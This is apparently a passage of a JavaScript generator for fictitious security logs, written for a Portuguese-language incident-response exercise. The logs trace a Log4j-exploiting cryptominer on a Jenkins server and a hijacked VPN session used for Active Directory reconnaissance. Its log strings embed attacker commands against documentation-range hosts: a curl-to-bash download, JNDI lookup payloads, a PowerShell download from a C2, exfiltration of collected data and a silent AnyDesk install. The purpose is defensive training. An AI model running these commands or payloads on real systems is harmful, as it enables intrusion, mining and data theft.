'use strict';
// Gerador determinístico de logs sintéticos (Splunk / QRadar / Falcon).
// Todos os dados são fictícios. IPs de atacantes usam faixas RFC 5737.

function rng(seed) {
  return function () {
    seed |= 0; seed = (seed + 0x6D2B79F5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const R = rng(20261103);
const pick = (a) => a[Math.floor(R() * a.length)];
const int = (a, b) => a + Math.floor(R() * (b - a + 1));
const pad = (n, l = 2) => String(n).padStart(l, '0');
// Horários em BRT (naive). Mês 10 = novembro, 9 = outubro.
const T = (d, h, m = 0, s = 0, ms = 0) => Date.UTC(2026, 10, d, h, m, s, ms);
const TO = (d, h, m = 0, s = 0) => Date.UTC(2026, 9, d, h, m, s);
const iso = (t) => new Date(t).toISOString().replace('Z', '-03:00');
const hex = (n) => Array.from({ length: n }, () => '0123456789abcdef'[int(0, 15)]).join('');
const kv = (o) => Object.entries(o).map(([k, v]) => `${k}=${/[\s=]/.test(String(v)) ? JSON.stringify(String(v)) : v}`).join(' ');
const spl = (t, host, st, o) => ({ t, line: `${iso(t)} host=${host} sourcetype=${st} ${kv(o)}` });
const raw = (t, line) => ({ t, line });
const J = (s) => '$' + '{jndi:' + s + '}'; // evita interpolação em template literals
const dstamp = (t) => new Date(t).toISOString().slice(0, 10);
const tstamp = (t) => new Date(t).toISOString().slice(11, 19);

const A = { // atacante B (ameaça real)
  vpn: '198.51.100.77', exfil: '198.51.100.200', c2: '192.0.2.45', pivot: 'wks-log-0231', pivotIp: '10.20.30.231',
  box: 'DESKTOP-9QX2T1L',
};
const M = { scanner: '192.0.2.60', pool: '192.0.2.88' }; // minerador (ator A)
const USERS = ['mfernandes', 'cbarros', 'tlima', 'pnogueira', 'agomes', 'rsouza', 'lmendes', 'dalmeida', 'fcarvalho', 'bribeiro'];
const wk = () => `wks-${pick(['log', 'fin', 'ti'])}-${pad(int(1, 320), 4)}`;
const wkIp = () => `10.20.${pick([30, 31, 32])}.${int(2, 250)}`;
const HOMEIPS = ['179.56.112.40', '189.12.77.130', '200.171.4.88', '177.43.210.9', '187.58.31.22', '191.32.8.140'];

let CUR = null;
const bulkFor = require('./bulk')({ spl, raw, iso, dstamp, tstamp, T, TO, pad, csvRow: (r) => r.map((x, i) => (i >= 6 ? '"' + String(x).replace(/"/g, '""') + '"' : x)).join(',') });
function render(header, items, opts = {}) {
  if (CUR) items = items.concat(bulkFor(CUR));
  const lines = items.slice().sort((a, b) => a.t - b.t).map((i) => i.line);
  return header.map((h) => '# ' + h).join('\n') + '\n\n' + (opts.pre ? opts.pre + '\n' : '') + lines.join('\n') + (opts.post ? '\n\n' + opts.post : '') + '\n';
}
const csvq = (s) => '"' + String(s).replace(/"/g, '""') + '"';
const csvRow = (r) => r.map((x, i) => (i >= 6 ? csvq(x) : x)).join(',');

function benignLogons(host, t0, t1, n) {
  const out = [];
  for (let i = 0; i < n; i++) {
    const t = t0 + Math.floor(R() * (t1 - t0));
    const u = pick(USERS);
    out.push(spl(t, host, 'WinEventLog:Security', { EventCode: 4624, Logon_Type: pick([2, 3, 3, 3, 10]), Account_Name: u, Source_Network_Address: wkIp(), Workstation_Name: wk(), Authentication_Package: 'Kerberos' }));
  }
  return out;
}

const docs = [];
const add = (id, day, source, title, tag, header, build) => docs.push({ id, day, type: 'evidence', source, title, tag, build: () => { CUR = id; try { return build(header); } finally { CUR = null; } } });

// ---------------------------------------------------------------- DIA 1
add('d1-falcon-detections', 1, 'CrowdStrike Falcon', 'Exportação de detecções (28/10 a 03/11)', 'clue-a', [
  'Falcon > Endpoint detections > Export CSV', 'Janela: 2026-10-28 00:00 a 2026-11-03 23:59 (-03:00) | Severidade: todas | Hosts: todos',
  'Colunas: timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action',
], (h) => {
  const rows = [];
  const r = (t, host, user, sev, tac, tech, desc, file, cmd, act) => rows.push({ t, line: csvRow([iso(t), host, user, sev, tac, tech, desc, file, cmd, act]) });
  // Ator A: minerador
  r(TO(29, 9, 15, 22), 'jenkins-ci01', 'jenkins', 'Low', 'Execution', 'T1059.004', 'Suspicious shell: curl piped to bash from java parent', 'bash', `/bin/sh -c curl -s http://${M.pool}:8080/x.sh | bash`, 'Detected (monitor)');
  r(TO(29, 9, 16, 5), 'jenkins-ci01', 'jenkins', 'Medium', 'Persistence', 'T1053.003', 'Crontab modified by non-interactive process', 'crontab', '(crontab -l; echo "*/10 * * * * /var/tmp/.cache/kworker.sh") | crontab -', 'Detected (monitor)');
  r(T(3, 13, 58, 41), 'jenkins-ci01', 'jenkins', 'High', 'Impact', 'T1496', 'Cryptominer: process communicates with known mining pool', 'kworker', `/var/tmp/.cache/kworker -o stratum+tcp://xmr-pool.example.net:3333 -u 48FAKEXMRWALLETEXAMPLE --donate-level=1 -B`, 'Detected (Linux policy: prevention disabled)');
  // Ator B: sinais baixos e escondidos
  r(T(3, 2, 23, 10), A.pivot, 'jsilva', 'Low', 'Discovery', 'T1033', 'System owner/user discovery', 'whoami.exe', 'whoami /all', 'Detected (monitor)');
  r(T(3, 2, 24, 31), A.pivot, 'jsilva', 'Low', 'Discovery', 'T1482', 'Domain trust discovery', 'nltest.exe', 'nltest /dclist:atlantica.local', 'Detected (monitor)');
  // Ruído
  const noise = [
    ['Low', 'Persistence', 'T1547.001', 'Autorun registry key modified by installer', 'setup.exe', '"C:\\Users\\{u}\\Downloads\\setup.exe" /S', 'Detected (monitor)'],
    ['Low', 'Execution', 'T1059.001', 'PowerShell with encoded command run by management agent', 'powershell.exe', 'powershell.exe -NoP -NonI -W Hidden -Enc RwBlAHQALQBIAG8AdABGAGkAeAA=', 'Detected (monitor)'],
    ['Informational', 'Execution', '-', 'Potentially unwanted program: uTorrent', 'utorrent.exe', 'utorrent.exe /MINIMIZED', 'Detected (monitor)'],
    ['Low', 'Defense Evasion', 'T1027', 'Packed executable (UPX)', 'toolbar_helper.exe', 'toolbar_helper.exe', 'Quarantined'],
    ['Medium', 'Credential Access', 'T1003', 'Credential-access heuristics on security agent (likely false positive)', 'nessus-agent.exe', 'nessus-agent.exe --scan-local', 'Detected (monitor)'],
    ['Low', 'Execution', 'T1204.002', 'Macro-enabled Office document opened', 'EXCEL.EXE', 'EXCEL.EXE /dde "C:\\Users\\{u}\\Documents\\planilha_fretes.xlsm"', 'Detected (monitor)'],
    ['Informational', 'Discovery', 'T1135', 'Network share discovery by backup client', 'net.exe', 'net view \\\\fs01', 'Detected (monitor)'],
  ];
  for (let i = 0; i < 36; i++) {
    const n = pick(noise); const u = pick(USERS); const t = TO(28, 0) + Math.floor(R() * 6 * 86400000);
    const host = n[3].includes('security agent') ? pick(['fs01', 'dc02', 'erp-db01']) : wk();
    r(t, host, n[3].includes('security agent') ? 'svc_nessus' : u, n[0], n[1], n[2], n[3], n[4], n[5].replace('{u}', u), n[6]);
  }
  return render(h, rows, { pre: 'timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action' });
});

add('d1-fw-network', 1, 'Splunk (network)', 'FortiGate: tráfego de jenkins-ci01 e portas de mineração', 'clue-a', [
  'index=network sourcetype=fgt_traffic (srcip=10.20.5.14 OR dstip=10.20.5.14 OR dstport=3333 OR dstip=192.0.2.88) earliest=10/28 latest=11/04',
  'Amostra: eventos selecionados, não todos',
], (h) => {
  const o = [];
  const f = (t, src, sp, dst, dp, act, policy, sent, rcvd, svc) => o.push(raw(t, `date=${dstamp(t)} time=${tstamp(t)} devname=fw-edge01 srcip=${src} srcport=${sp} dstip=${dst} dstport=${dp} proto=6 action=${act} policy="${policy}" service=${svc || 'tcp/' + dp} sentbyte=${sent} rcvdbyte=${rcvd}`));
  f(TO(29, 9, 11, 52), M.scanner, 51802, '203.0.113.12', 8443, 'accept', 'Publicacao-Jenkins', 920, 1840, 'HTTPS');
  f(TO(29, 9, 12, 4), M.scanner, 51824, '203.0.113.12', 8443, 'accept', 'Publicacao-Jenkins', 1322, 2871, 'HTTPS');
  f(TO(29, 9, 14, 40), '10.20.5.14', 40122, M.pool, 8080, 'accept', 'Servidores-Out', 920, 18201, 'tcp/8080');
  f(TO(29, 9, 15, 10), '10.20.5.14', 40190, M.pool, 8080, 'accept', 'Servidores-Out', 840, 3482191, 'tcp/8080');
  // Conexões ao pool a cada ~6h, mostrando continuidade
  for (let t = TO(29, 9, 20); t < T(3, 15, 0); t += 6 * 3600000 + int(0, 900) * 1000)
    f(t, '10.20.5.14', int(32000, 60000), M.pool, 3333, 'accept', 'Servidores-Out', int(30000, 90000), int(8000, 14000), 'tcp/3333');
  // Tráfego legítimo do host: fornecedor do WMS e infraestrutura
  for (let i = 0; i < 18; i++) {
    const t = TO(28, 0) + Math.floor(R() * 7 * 86400000);
    f(t, '10.20.5.14', int(32000, 60000), '203.0.113.50', 443, 'accept', 'Vendor-WMS', int(5000, 90000), int(20000, 900000), 'HTTPS');
  }
  for (let i = 0; i < 8; i++) { const t = TO(28, 0) + Math.floor(R() * 7 * 86400000); f(t, '10.20.5.14', int(32000, 60000), '10.20.1.10', 53, 'accept', 'Servidores-DNS', 91, 210, 'DNS'); }
  // Scanners de internet batendo na publicação 8443
  for (let i = 0; i < 12; i++) {
    const t = TO(28, 0) + Math.floor(R() * 7 * 86400000);
    f(t, `192.0.2.${int(100, 200)}`, int(32000, 60000), '203.0.113.12', 8443, pick(['accept', 'accept', 'deny']), 'Publicacao-Jenkins', int(300, 1400), int(300, 2500), 'HTTPS');
  }
  // Mineração: sem movimentação lateral (nenhuma conexão para 10.20.x além de DNS)
  return render(h, o, { post: 'Observação do analista: nenhum fluxo de 10.20.5.14 para servidores internos além de DNS foi encontrado na janela.' });
});

add('d1-tomcat-access', 1, 'Splunk (linux)', 'jenkins-ci01: Tomcat access log e catalina.out (28/10 a 03/11)', 'clue-a', [
  'index=linux host=jenkins-ci01 (source=*localhost_access_log* OR source=*catalina.out) earliest=10/28 latest=11/04',
], (h) => {
  const o = []; const ua = ['Mozilla/5.0 (X11; Linux x86_64)', 'curl/7.81.0', 'zgrab/0.x', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/118', 'python-requests/2.31'];
  const L = (t, ip, req, st, bytes, agent) => { const d = new Date(t); const mon = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][d.getUTCMonth()]; o.push(raw(t, `${ip} - - [${pad(d.getUTCDate())}/${mon}/2026:${tstamp(t)} -0300] "${req}" ${st} ${bytes} "-" "${agent}"`)); };
  // Ataque real ao Jenkins (ator A)
  L(TO(29, 9, 11, 52), M.scanner, 'GET /login?from=%2F HTTP/1.1', 200, 2871, J('ldap://' + M.pool + ':1389/a'));
  L(TO(29, 9, 12, 4), M.scanner, 'GET /login?from=%2F HTTP/1.1', 200, 2871, J('ldap://' + M.pool + ':1389/Basic/Command/Base64/Y3VybCAtcyBodHRwOi8v'));
  L(TO(29, 9, 12, 30), M.scanner, 'GET /script HTTP/1.1', 403, 811, 'Mozilla/5.0');
  // Varredura autorizada do Nessus (ruído com strings JNDI)
  for (const [d, h2] of [[29, 1], [2, 1]]) for (let i = 0; i < 6; i++) {
    const t = (d === 29 ? TO : T)(d, h2, 12 + i, int(0, 59));
    L(t, '10.20.9.5', pick(['GET /login HTTP/1.1', 'GET /jenkins/ HTTP/1.1', 'POST /j_acegi_security_check HTTP/1.1']), 200, int(900, 3400), 'Mozilla/5.0 (compatible; Nessus) X-Api-Version: ' + J('ldap://nessus-cb.atlantica.local/t' + i));
  }
  // Fornecedor legítimo e scanners de internet
  for (let i = 0; i < 25; i++) L(TO(28, 0) + Math.floor(R() * 7 * 86400000), '203.0.113.50', pick(['GET /job/wms-build/lastBuild/api/json HTTP/1.1', 'POST /job/wms-build/build HTTP/1.1', 'GET /job/wms-deploy/ HTTP/1.1']), 200, int(700, 18000), 'Jenkins-WMS-Connector/3.2');
  for (let i = 0; i < 18; i++) L(TO(28, 0) + Math.floor(R() * 7 * 86400000), `192.0.2.${int(100, 200)}`, pick(['GET / HTTP/1.1', 'GET /robots.txt HTTP/1.1', 'GET /.env HTTP/1.1', 'GET /manager/html HTTP/1.1']), pick([200, 403, 404]), int(200, 3000), pick(ua));
  o.push(raw(TO(29, 9, 12, 5), `${iso(TO(29, 9, 12, 5))} catalina.out WARN [http-nio-8443-exec-7] org.apache.logging.log4j.core.lookup.JndiLookup - Error looking up JNDI resource [ldap://${M.pool}:1389/Basic/Command/Base64/Y3VybCAtcy...]`));
  o.push(raw(TO(29, 9, 14, 38), `${iso(TO(29, 9, 14, 38))} auth.log jenkins-ci01 sudo: jenkins : TTY=unknown ; USER=root ; COMMAND=/bin/bash -c curl -s http://${M.pool}:8080/x.sh | bash`));
  return render(h, o, { post: 'Versão do Log4j em uso (inventário): log4j-core-2.14.1.jar' });
});

add('d1-qradar-offenses', 1, 'IBM QRadar', 'Lista de offenses (28/10 a 03/11)', 'clue-b', [
  'QRadar > Offenses > All Offenses | Intervalo: 28/10 a 03/11 | Inclui fechadas (Include Closed = Yes)',
], (h) => {
  const hdr = 'ID    | Descrição                                                    | Mag | Origem                    | Início            | Eventos | Status';
  const rows = [
    '1019  | Brute force RDP de IPs externos                               | 4   | múltiplos (192.0.2.0/24)  | 02/11 03:10       | 18430   | ABERTA (bloqueado no FortiGate)',
    '1020  | Port scan a partir de host interno                            | 5   | 10.20.9.5 (nessus01)      | 29/10 01:00       | 22714   | FECHADA por analista: "scanner Nessus autorizado"',
    '1021  | Comunicação com pool de mineração de criptomoedas             | 7   | 10.20.5.14 > 192.0.2.88   | 03/11 14:03       | 1312    | ABERTA',
    '1022  | P2P / BitTorrent                                              | 3   | wks-fin-0112              | 30/10 11:20       | 88      | ABERTA',
    '1023  | VPN: país atípico para o usuário (geo anomaly)               | 4   | jsilva / 198.51.100.77    | 03/11 02:16       | 14      | FECHADA (regra automática FP-GeoIP-Tuning-07)',
    '1024  | Múltiplas falhas de login (4625) de uma origem                | 3   | 10.20.9.5 (nessus01)      | 29/10 01:20       | 640     | FECHADA (whitelist do scanner)',
    '1025  | VPN: login de país atípico (usuário em viagem corporativa)   | 4   | agomes / 85.240.17.9      | 03/11 08:10       | 3       | FECHADA por analista: "confirmado com o gerente"',
    '1026  | Acesso a URL de phishing bloqueada                            | 2   | caixa de grupo            | 31/10 09:00       | 6       | FECHADA',
  ];
  const post = [
    'Regras de ajuste/supressão ativas (QRadar > Rules):',
    '  FP-GeoIP-Tuning-07 : fecha automaticamente offenses de "VPN geo anomaly" com magnitude < 5 (criada em 12/09 por NortelTI, motivo: falsos positivos com operadoras móveis)',
    '  Scanner-Whitelist  : ignora alertas originados em 10.20.9.5',
  ].join('\n');
  return render(h, [raw(0, hdr), ...rows.map((x, i) => raw(i + 1, x))], { post });
});

// ---------------------------------------------------------------- DIA 2
add('d2-netscaler', 2, 'Splunk (netscaler)', 'NetScaler ns-gw01: sessões VPN e requisições HTTP (02/11 a 04/11)', 'core', [
  'index=netscaler host=ns-gw01 earliest=11/02 latest=11/04:12:00',
  'Filtro aplicado: event IN (LOGIN, LOGOUT, LOGIN_FAILED, HTTPREQUEST, TCPCONN) | Amostra, não todos os eventos',
], (h) => {
  const o = []; let sid = 18390;
  const N = (t, ev, f) => o.push(spl(t, 'ns-gw01', 'citrix:netscaler:syslog', { event: ev, ...f }));
  const ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36';
  // Atividade legítima
  for (let d = 2; d <= 4; d++) for (const u of USERS.concat(['tlima', 'cbarros'])) {
    const t = T(d, int(7, 9), int(0, 59), int(0, 59)); if (d === 4 && t > T(4, 12)) continue;
    const ip = pick(HOMEIPS); const id = sid++; const vpn = '10.99.0.' + int(20, 250);
    N(t, 'LOGIN', { user: u, client_ip: ip, geo: 'BR', session_id: id, mfa: 'passed', vpn_ip: vpn, ua: 'Citrix Secure Access/24.2' });
    N(t + int(3, 9) * 3600000, 'LOGOUT', { user: u, client_ip: ip, session_id: id });
  }
  N(T(3, 8, 10, 44), 'LOGIN', { user: 'agomes', client_ip: '85.240.17.9', geo: 'PT', session_id: sid++, mfa: 'passed', vpn_ip: '10.99.0.77', ua: 'Citrix Secure Access/24.2' });
  for (let i = 0; i < 6; i++) N(T(int(2, 4), int(1, 22), int(0, 59)), 'LOGIN_FAILED', { user: pick(USERS), client_ip: pick(HOMEIPS), geo: 'BR', reason: 'bad_password' });
  // Sessão legítima de jsilva (nunca encerrada)
  N(T(2, 18, 2, 11), 'LOGIN', { user: 'jsilva', client_ip: '179.56.112.40', geo: 'BR', session_id: 18423, mfa: 'passed', vpn_ip: '10.99.0.14', ua: 'Citrix Secure Access/24.2' });
  N(T(2, 18, 2, 40), 'TCPCONN', { user: 'jsilva', session_id: 18423, client_ip: '179.56.112.40', dst: '10.20.30.188:3389', note: 'RDP proxy' });
  // Atacante: requisições ao endpoint OpenID (memória vazada)
  for (let i = 0; i < 14; i++) N(T(2, 23, 41, 7 + i * 4), 'HTTPREQUEST', { client_ip: A.vpn, geo: 'NL', method: 'GET', uri: '/oauth/idp/.well-known/openid-configuration', host_header_len: 6144, status: 200, bytes: 131000 + int(0, 400), ua: 'python-requests/2.31.0' });
  // Atacante: reutilização da sessão 18423 sem LOGIN
  N(T(3, 2, 14, 7, 332), 'HTTPREQUEST', { user: 'jsilva', session_id: 18423, client_ip: A.vpn, geo: 'NL', method: 'GET', uri: '/vpn/index.html', status: 200, bytes: 14203, ua });
  N(T(3, 2, 14, 9, 101), 'HTTPREQUEST', { user: 'jsilva', session_id: 18423, client_ip: A.vpn, geo: 'NL', method: 'GET', uri: '/vpn/api/resources', status: 200, bytes: 5110, ua });
  N(T(3, 2, 19, 11), 'TCPCONN', { user: 'jsilva', session_id: 18423, client_ip: A.vpn, geo: 'NL', dst: `${A.pivotIp}:3389`, note: 'RDP proxy' });
  N(T(4, 1, 33, 20), 'HTTPREQUEST', { user: 'jsilva', session_id: 18423, client_ip: A.vpn, geo: 'NL', method: 'GET', uri: '/vpn/api/resources', status: 200, bytes: 5110, ua });
  N(T(4, 1, 33, 52), 'TCPCONN', { user: 'jsilva', session_id: 18423, client_ip: A.vpn, geo: 'NL', dst: `${A.pivotIp}:3389`, note: 'RDP proxy' });
  // Outras tentativas do mesmo IP que falharam
  for (let i = 0; i < 4; i++) N(T(3, 2, 10, 2 + i * 7), 'HTTPREQUEST', { client_ip: A.vpn, geo: 'NL', method: 'GET', uri: '/vpn/index.html', session_id: 18400 + i, status: 401, bytes: 311, ua });
  return render(h, o);
});

add('d2-wineventlog', 2, 'Splunk (wineventlog)', 'Windows Security: wks-log-0231 e dc01 (03/11 02:00 a 04/11 02:30)', 'core', [
  'index=wineventlog (host=wks-log-0231 OR host=dc01) earliest=11/03:00:00 latest=11/04:02:30 (EventCode IN (4624,4625,4688,4778,1149))',
], (h) => {
  const o = [];
  const W = (t, host, code, f, st) => o.push(spl(t, host, st || 'WinEventLog:Security', { EventCode: code, ...f }));
  // Dono legítimo da máquina
  W(T(2, 18, 1, 12), A.pivot, 4634, { Account_Name: 'rsouza', note: 'logoff' });
  W(T(3, 8, 5, 40), A.pivot, 4624, { Logon_Type: 2, Account_Name: 'rsouza', Workstation_Name: A.pivot, Authentication_Package: 'Negotiate' });
  // Atacante: logon por RDP vindo do pool VPN
  W(T(3, 2, 19, 12), A.pivot, 1149, { User: 'jsilva', Source_Network_Address: '10.99.0.14' }, 'WinEventLog:TerminalServices-RemoteConnectionManager');
  W(T(3, 2, 19, 13), A.pivot, 4624, { Logon_Type: 10, Account_Name: 'jsilva', Source_Network_Address: '10.99.0.14', Workstation_Name: '-', Logon_Process: 'User32', Authentication_Package: 'Negotiate' });
  W(T(3, 2, 19, 14), A.pivot, 4778, { Account_Name: 'jsilva', Client_Name: A.box, Client_Address: '10.99.0.14', Session_Name: 'RDP-Tcp#4' });
  const cmds = [
    [2, 23, 10, 'C:\\Windows\\System32\\whoami.exe', 'whoami /all'],
    [2, 24, 31, 'C:\\Windows\\System32\\nltest.exe', 'nltest /dclist:atlantica.local'],
    [2, 25, 3, 'C:\\Windows\\System32\\net.exe', 'net group "Domain Admins" /domain'],
    [2, 25, 40, 'C:\\Windows\\System32\\net.exe', 'net group "Enterprise Admins" /domain'],
    [2, 26, 12, 'C:\\Windows\\System32\\ipconfig.exe', 'ipconfig /all'],
    [2, 31, 8, 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell -ep bypass -c "iwr http://' + A.c2 + '/a.zip -OutFile C:\\Users\\Public\\a.zip; Expand-Archive C:\\Users\\Public\\a.zip C:\\ProgramData\\Intel"'],
    [2, 35, 2, 'C:\\ProgramData\\Intel\\ntupd.exe', 'ntupd.exe -f "(objectcategory=person)" -csv > C:\\ProgramData\\Intel\\u.txt'],
    [2, 41, 17, 'C:\\ProgramData\\Intel\\svchelper.exe', 'svchelper.exe -c All --zipfilename c.zip'],
  ];
  for (const [d, m, s, img, cl] of cmds) W(T(3, d, m, s), A.pivot, 4688, { Account_Name: 'jsilva', New_Process_Name: img, Creator_Process_Name: 'C:\\Windows\\System32\\cmd.exe', Command_Line: cl });
  W(T(4, 1, 50, 4), A.pivot, 4688, { Account_Name: 'jsilva', New_Process_Name: 'C:\\ProgramData\\AnyDesk\\AnyDesk.exe', Creator_Process_Name: 'C:\\Windows\\System32\\cmd.exe', Command_Line: 'AnyDesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent' });
  W(T(4, 1, 50, 31), A.pivot, 4688, { Account_Name: 'jsilva', New_Process_Name: 'C:\\Windows\\System32\\cmd.exe', Creator_Process_Name: 'C:\\Windows\\System32\\cmd.exe', Command_Line: 'cmd /c echo ********** | AnyDesk.exe --set-password' });
  // dc01: consultas LDAP em volume vindas da estação de pivô
  W(T(3, 2, 35, 2), 'dc01', 4624, { Logon_Type: 3, Account_Name: 'jsilva', Source_Network_Address: A.pivotIp, Workstation_Name: A.pivot, Authentication_Package: 'Kerberos' });
  W(T(3, 2, 35, 20), 'dc01', 1644, { note: 'LDAP search: 41,022 entries returned', Client: `${A.pivotIp}:51277`, Filter: '(objectCategory=person)' }, 'ActiveDirectory:Diagnostics');
  W(T(3, 2, 42, 50), 'dc01', 1644, { note: 'LDAP search: 188,490 entries returned (sessions/ACLs)', Client: `${A.pivotIp}:51410`, Filter: '(objectClass=*)' }, 'ActiveDirectory:Diagnostics');
  // Ruído: Nessus (segundas e quintas), logons normais, falhas de usuários
  for (let i = 0; i < 16; i++) { const t = T(2, 1, 0) + Math.floor(R() * 4 * 3600000); W(t, A.pivot, pick([4624, 4625]), { Logon_Type: 3, Account_Name: 'svc_nessus', Source_Network_Address: '10.20.9.5', Workstation_Name: 'NESSUS01' }); }
  for (let i = 0; i < 14; i++) { const t = T(3, 7, 0) + Math.floor(R() * 10 * 3600000); W(t, 'dc01', 4624, { Logon_Type: 3, Account_Name: pick(USERS), Source_Network_Address: wkIp(), Workstation_Name: wk(), Authentication_Package: 'Kerberos' }); }
  for (let i = 0; i < 5; i++) W(T(3, int(8, 17), int(0, 59)), 'dc01', 4625, { Logon_Type: 3, Account_Name: pick(USERS), Source_Network_Address: wkIp(), Failure_Reason: 'Unknown user name or bad password' });
  for (let i = 0; i < 6; i++) W(T(3, int(8, 17), int(0, 59)), A.pivot, 4688, { Account_Name: 'rsouza', New_Process_Name: pick(['C:\\Program Files\\Armazena\\wms-client.exe', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe']), Creator_Process_Name: 'C:\\Windows\\explorer.exe', Command_Line: '' });
  return render(h, o);
});

add('d2-falcon-processtree', 2, 'CrowdStrike Falcon', 'Telemetria de processos e rede: wks-log-0231', 'core', [
  'Falcon > Investigate > Event search | host=wks-log-0231 | 2026-11-03 02:00 a 04:00 e 2026-11-04 01:30 a 02:00',
  'Formato: timestamp | evento | usuário | pai > processo | detalhes',
], (h) => {
  const o = []; const E = (t, ev, u, chain, det) => o.push(raw(t, `${iso(t)} | ${ev.padEnd(18)} | ${u.padEnd(7)} | ${chain} | ${det}`));
  E(T(3, 2, 19, 20), 'ProcessRollup2', 'jsilva', 'userinit.exe > explorer.exe', 'sessão RDP iniciada (RDP-Tcp#4)');
  E(T(3, 2, 23, 5), 'ProcessRollup2', 'jsilva', 'rdpclip.exe > cmd.exe', 'cmd.exe /c whoami /all');
  E(T(3, 2, 24, 29), 'ProcessRollup2', 'jsilva', 'cmd.exe > nltest.exe', 'nltest /dclist:atlantica.local');
  E(T(3, 2, 25, 0), 'ProcessRollup2', 'jsilva', 'cmd.exe > net.exe', 'net group "Domain Admins" /domain');
  E(T(3, 2, 31, 8), 'ProcessRollup2', 'jsilva', 'cmd.exe > powershell.exe', 'iwr http://' + A.c2 + '/a.zip -OutFile C:\\Users\\Public\\a.zip');
  E(T(3, 2, 31, 9), 'NetworkConnectIP4', 'jsilva', 'powershell.exe', `RemoteAddressIP4=${A.c2} RemotePort=80 Protocol=TCP`);
  E(T(3, 2, 31, 12), 'NewExecutableWritten', 'jsilva', 'powershell.exe', 'C:\\Users\\Public\\a.zip sha256=' + hex(64));
  E(T(3, 2, 34, 50), 'ProcessRollup2', 'jsilva', 'cmd.exe > ntupd.exe', `ntupd.exe -f "(objectcategory=person)" (sha256=${hex(64)}, arquivo original: AdFind.exe)`);
  E(T(3, 2, 41, 17), 'ProcessRollup2', 'jsilva', 'cmd.exe > svchelper.exe', `svchelper.exe -c All (sha256=${hex(64)}, arquivo original: SharpHound.exe)`);
  E(T(3, 2, 47, 3), 'NetworkConnectIP4', 'jsilva', 'svchelper.exe', 'RemoteAddressIP4=10.20.1.10 RemotePort=389 (3.114 conexões em 90 s)');
  E(T(3, 2, 52, 10), 'ProcessRollup2', 'jsilva', 'cmd.exe > powershell.exe', 'Compress-Archive C:\\ProgramData\\Intel\\*.json C:\\ProgramData\\Intel\\c.zip');
  E(T(3, 2, 55, 40), 'NetworkConnectIP4', 'jsilva', 'powershell.exe', `RemoteAddressIP4=${A.c2} RemotePort=443 Protocol=TCP BytesSent=2.4MB`);
  E(T(4, 1, 50, 4), 'ProcessRollup2', 'jsilva', 'cmd.exe > AnyDesk.exe', 'AnyDesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent');
  E(T(4, 1, 50, 20), 'ServiceInstalled', 'SYSTEM', 'services.exe', 'AnyDesk Service (auto-start)');
  E(T(4, 1, 50, 45), 'NetworkConnectIP4', 'SYSTEM', 'AnyDesk.exe', 'RemoteAddressIP4=203.0.113.88 (relay) RemotePort=443');
  // Legítimo
  E(T(3, 8, 6, 2), 'ProcessRollup2', 'rsouza', 'explorer.exe > wms-client.exe', '"C:\\Program Files\\Armazena\\wms-client.exe"');
  E(T(3, 9, 12, 41), 'ProcessRollup2', 'rsouza', 'explorer.exe > EXCEL.EXE', 'EXCEL.EXE planilha_expedicao.xlsx');
  return render(h, o);
});

add('d2-qradar-offenses', 2, 'IBM QRadar', 'Offenses abertas em 03/11 e 04/11', 'clue-b', [
  'QRadar > Offenses | Intervalo: 03/11 a 04/11 | Inclui fechadas',
], (h) => {
  const rows = [
    '1027  | Rare process: ferramenta de acesso remoto instalada (AnyDesk)            | 2   | wks-log-0231              | 04/11 01:50 | 3     | ABERTA (fila de baixa prioridade)',
    '1028  | Descoberta de AD: múltiplos comandos net/nltest                          | 3   | wks-log-0231              | 03/11 02:25 | 27    | ABERTA (sem responsável)',
    '1029  | Volume anômalo de consultas LDAP a partir de uma estação                  | 4   | 10.20.30.231 > dc01       | 03/11 02:36 | 3     | FECHADA por analista: "provável SCCM"',
    '1030  | Execução de PowerShell codificado por svc_sccm (terça)                    | 3   | várias estações           | 03/11 20:00 | 412   | FECHADA (SCCM autorizado)',
    '1031  | Brute force RDP de IPs externos                                           | 4   | múltiplos                 | 03/11 03:10 | 17220 | ABERTA (bloqueado no FortiGate)',
    '1032  | Comunicação com pool de mineração de criptomoedas (cont.)                  | 7   | 10.20.5.14 > 192.0.2.88   | 03/11 14:03 | 2488  | ABERTA (escalada para o P2)',
    '1033  | Beaconing periódico para domínio presente em feed de ameaças              | 6   | wks-com-0066 > 203.0.113.88 | 04/11 06:02 | 1440  | ABERTA (aguardando análise)',
  ];
  return render(h, rows.map((x, i) => raw(i, x)), { pre: 'ID    | Descrição                                                                 | Mag | Origem                    | Início      | Eventos | Status' });
});

add('d2-rdp-bruteforce', 2, 'Splunk (network)', 'FortiGate: negações de RDP vindas da internet (amostra)', 'noise', [
  'index=network sourcetype=fgt_traffic dstport=3389 action=deny earliest=11/02 latest=11/04 | amostra de 940 de 36.114 eventos',
], (h) => {
  const o = [];
  for (let i = 0; i < 40; i++) { const t = T(int(2, 4), int(0, 23), int(0, 59), int(0, 59)); o.push(raw(t, `date=${dstamp(t)} time=${tstamp(t)} devname=fw-edge01 srcip=192.0.2.${int(100, 250)} dstip=203.0.113.${int(11, 20)} dstport=3389 proto=6 action=deny policy="Deny-RDP-Inbound" countconn=${int(1, 40)}`)); }
  return render(h, o, { post: 'Resumo: 100% negado pelo FortiGate. Nenhum RDP externo aceito na janela.' });
});

// ---------------------------------------------------------------- DIA 3
add('d3-falcon-detections', 3, 'CrowdStrike Falcon', 'Detecções de 05/11 (estações e servidores)', 'core', [
  'Falcon > Endpoint detections > Export CSV', 'Janela: 2026-11-05 00:00 a 2026-11-06 01:00 | Severidade: todas',
  'Colunas: timestamp,hostname,user,severity,tactic,technique,description,filename,cmdline,action',
], (h) => {
